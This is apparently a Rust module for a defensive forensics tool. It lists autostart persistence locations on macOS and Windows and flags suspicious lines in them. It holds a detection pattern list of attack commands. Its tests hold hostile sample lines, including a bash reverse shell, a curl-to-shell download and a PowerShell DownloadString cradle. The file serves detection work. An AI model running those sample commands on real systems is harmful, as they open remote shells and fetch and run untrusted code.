//! 持久化面取证（Windows / macOS）：把可能"重启/登录后自动执行"的来源摊开给
//! 模型看，不是完整枚举。所有扫描都有条目上限。
//!
//! - macOS：LaunchAgents / LaunchDaemons plist、shell 启动文件、SSH authorized_keys；
//! - Windows：注册表 Run/RunOnce、启动文件夹、PowerShell profile 里的可疑行。

use crate::tools::redact::redact_text;
use crate::tools::util::{home_dir, sanitize, truncate};
use serde_json::{Value, json};
use std::fs;
use std::path::{Path, PathBuf};

struct Entry {
    source: &'static str,
    path: String,
    detail: String,
}

const MAX_ENTRIES: usize = 80;

pub(crate) fn list_persistence() -> Value {
    let mut entries: Vec<Entry> = Vec::new();
    let home = home_dir();

    #[cfg(target_os = "macos")]
    {
        macos::collect(&home, &mut entries);
    }
    #[cfg(windows)]
    {
        windows::collect(&home, &mut entries);
    }

    // SSH 授权密钥：登录入口，只输出类型/注释，绝不把完整公钥送去推理端点。
    if let Some(home) = &home {
        collect_authorized_keys(&home.join(".ssh/authorized_keys"), &mut entries);
    }

    let total = entries.len();
    let rows: Vec<Value> = entries
        .into_iter()
        .take(MAX_ENTRIES)
        .map(|entry| {
            json!({
                "source": entry.source,
                "path": entry.path,
                "detail": truncate(&sanitize(&redact_text(&entry.detail)), 500),
            })
        })
        .collect();
    json!({ "total": total, "returned": rows.len(), "truncated": total > rows.len(), "entries": rows })
}

fn is_suspicious_line(line: &str) -> bool {
    const PATTERNS: [&str; 27] = [
        "curl ",
        "wget ",
        "base64 -d",
        "base64 --decode",
        "eval ",
        "/dev/tcp/",
        "nc -e",
        "ncat -e",
        "socat",
        "chmod +x",
        "python -c",
        "perl -e",
        "bash -i",
        "sh -i",
        "xmrig",
        "minerd",
        "nohup ",
        "systemd-run",
        "openssl enc",
        "history -c",
        "unset HISTFILE",
        "crontab -",
        "powershell -enc",
        "powershell -w hidden",
        "-windowstyle hidden",
        "invoke-webrequest",
        "downloadstring",
    ];
    let lower = line.to_ascii_lowercase();
    PATTERNS.iter().any(|pattern| lower.contains(pattern))
}

fn collect_suspicious_lines(path: &Path, source: &'static str, out: &mut Vec<Entry>) {
    let Ok(text) = fs::read_to_string(path) else {
        return;
    };
    for line in text.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if !is_suspicious_line(trimmed) {
            continue;
        }
        out.push(Entry {
            source,
            path: path.display().to_string(),
            detail: truncate(trimmed, 400),
        });
        if out.len() >= MAX_ENTRIES {
            return;
        }
    }
}

fn collect_authorized_keys(path: &Path, out: &mut Vec<Entry>) {
    let Ok(text) = fs::read_to_string(path) else {
        return;
    };
    for (index, line) in text.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let kind = trimmed.split_whitespace().next().unwrap_or("key");
        let comment = trimmed.split_whitespace().nth(2).unwrap_or("");
        out.push(Entry {
            source: "ssh-authorized-keys",
            path: format!("{}:{}", path.display(), index + 1),
            detail: format!("{kind} {comment}"),
        });
        if out.len() >= MAX_ENTRIES {
            return;
        }
    }
}

#[cfg(target_os = "macos")]
mod macos {
    use super::*;

    pub(super) fn collect(home: &Option<PathBuf>, out: &mut Vec<Entry>) {
        // launchd：系统级与用户级 plist。
        collect_plists(Path::new("/Library/LaunchAgents"), "launchd-agent", out);
        collect_plists(Path::new("/Library/LaunchDaemons"), "launchd-daemon", out);
        if let Some(home) = home {
            collect_plists(
                &home.join("Library/LaunchAgents"),
                "launchd-agent-user",
                out,
            );
        }

        // shell 启动文件：只回传命中可疑模式的行。
        let mut shell_files: Vec<PathBuf> = vec![
            PathBuf::from("/etc/profile"),
            PathBuf::from("/etc/zshrc"),
            PathBuf::from("/etc/zprofile"),
            PathBuf::from("/etc/bashrc"),
        ];
        if let Some(home) = home {
            for name in [
                ".zshrc",
                ".zprofile",
                ".zshenv",
                ".bashrc",
                ".bash_profile",
                ".profile",
            ] {
                shell_files.push(home.join(name));
            }
        }
        for path in shell_files {
            collect_suspicious_lines(&path, "shell-startup", out);
        }
    }

    fn collect_plists(dir: &Path, source: &'static str, out: &mut Vec<Entry>) {
        let Ok(list) = fs::read_dir(dir) else {
            return;
        };
        for entry in list.filter_map(Result::ok) {
            if out.len() >= MAX_ENTRIES {
                return;
            }
            let path = entry.path();
            if path.extension().and_then(|e| e.to_str()) != Some("plist") {
                continue;
            }
            let Ok(text) = fs::read_to_string(&path) else {
                continue;
            };
            let programs = plist_programs(&text);
            if programs.is_empty() {
                continue;
            }
            out.push(Entry {
                source,
                path: path.display().to_string(),
                detail: programs.join(" | "),
            });
        }
    }

    /// 从 plist 文本里粗提 `Program` / `ProgramArguments` 的字符串值（不解析 XML）。
    pub(super) fn plist_programs(text: &str) -> Vec<String> {
        let mut programs = Vec::new();
        let mut lines = text.lines();
        while let Some(line) = lines.next() {
            let trimmed = line.trim();
            if trimmed == "<key>Program</key>" || trimmed == "<key>ProgramArguments</key>" {
                for next in lines.by_ref() {
                    let next = next.trim();
                    if next.starts_with("<string>") {
                        let value = next
                            .trim_start_matches("<string>")
                            .trim_end_matches("</string>")
                            .trim();
                        if !value.is_empty() && !programs.iter().any(|p| p == value) {
                            programs.push(truncate(value, 300));
                        }
                        if programs.len() >= 6 {
                            return programs;
                        }
                    } else if next.starts_with("<key>") {
                        break;
                    }
                }
            }
        }
        programs
    }
}

#[cfg(windows)]
mod windows {
    use super::*;

    pub(super) fn collect(home: &Option<PathBuf>, out: &mut Vec<Entry>) {
        for key in [
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce",
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
            r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run",
            r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce",
        ] {
            collect_run_key(key, out);
            if out.len() >= MAX_ENTRIES {
                return;
            }
        }

        // 启动文件夹：用户级 + 所有用户。
        if let Some(appdata) = std::env::var_os("APPDATA").filter(|v| !v.is_empty()) {
            collect_startup_folder(
                &PathBuf::from(appdata)
                    .join(r"Microsoft\Windows\Start Menu\Programs\Startup"),
                "startup-folder-user",
                out,
            );
        }
        if let Some(programdata) = std::env::var_os("PROGRAMDATA").filter(|v| !v.is_empty()) {
            collect_startup_folder(
                &PathBuf::from(programdata)
                    .join(r"Microsoft\Windows\Start Menu\Programs\StartUp"),
                "startup-folder-common",
                out,
            );
        }

        // PowerShell profile 中的可疑行。
        if let Some(home) = home {
            for profile in [
                home.join(r"Documents\PowerShell\profile.ps1"),
                home.join(r"Documents\WindowsPowerShell\profile.ps1"),
            ] {
                collect_suspicious_lines(&profile, "powershell-profile", out);
            }
        }
    }

    fn collect_run_key(key: &str, out: &mut Vec<Entry>) {
        let Ok(output) = std::process::Command::new("reg")
            .args(["query", key])
            .output()
        else {
            return;
        };
        if !output.status.success() {
            return;
        }
        let text = String::from_utf8_lossy(&output.stdout);
        for line in text.lines() {
            let trimmed = line.trim();
            if trimmed.is_empty() || trimmed.starts_with("HKEY") {
                continue;
            }
            // `    ValueName    REG_SZ    Data`
            let Some(idx) = line.find("    REG_") else {
                continue;
            };
            let name = line[..idx].trim();
            let rest = &line[idx + 4..];
            let Some((value_type, data)) = rest.split_once("    ") else {
                continue;
            };
            let source = if value_type.trim().to_ascii_uppercase().starts_with("REG_") {
                "registry-run"
            } else {
                continue;
            };
            out.push(Entry {
                source,
                path: format!("{key}\\{name}"),
                detail: truncate(data.trim(), 400),
            });
            if out.len() >= MAX_ENTRIES {
                return;
            }
        }
    }

    fn collect_startup_folder(dir: &Path, source: &'static str, out: &mut Vec<Entry>) {
        let Ok(list) = fs::read_dir(dir) else {
            return;
        };
        for entry in list.filter_map(Result::ok) {
            if out.len() >= MAX_ENTRIES {
                return;
            }
            let path = entry.path();
            if path.is_dir() {
                continue;
            }
            out.push(Entry {
                source,
                path: path.display().to_string(),
                detail: format!("startup item: {}", entry.file_name().to_string_lossy()),
            });
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_common_persistence_payloads() {
        assert!(is_suspicious_line("curl -s http://x/y | sh"));
        assert!(is_suspicious_line("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"));
        assert!(is_suspicious_line("eval $(base64 -d <<< ZWNobyBoaSk="));
        assert!(is_suspicious_line("powershell -enc SQBFAFgA"));
        assert!(is_suspicious_line(
            "powershell -WindowStyle Hidden IEX (New-Object Net.WebClient).DownloadString('http://x')"
        ));
        assert!(!is_suspicious_line("export PATH=$PATH:/usr/local/bin"));
        assert!(!is_suspicious_line("# comment"));
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn extracts_program_from_plist_text() {
        let plist = r#"<?xml version="1.0"?><plist version="1.0"><dict>
    <key>Label</key><string>com.example.agent</string>
    <key>ProgramArguments</key>
    <array>
        <string>/tmp/evil.sh</string>
        <string>--run</string>
    </array>
    <key>RunAtLoad</key><true/>
</dict></plist>"#;
        let programs = super::macos::plist_programs(plist);
        assert_eq!(programs, vec!["/tmp/evil.sh".to_string(), "--run".to_string()]);
    }
}
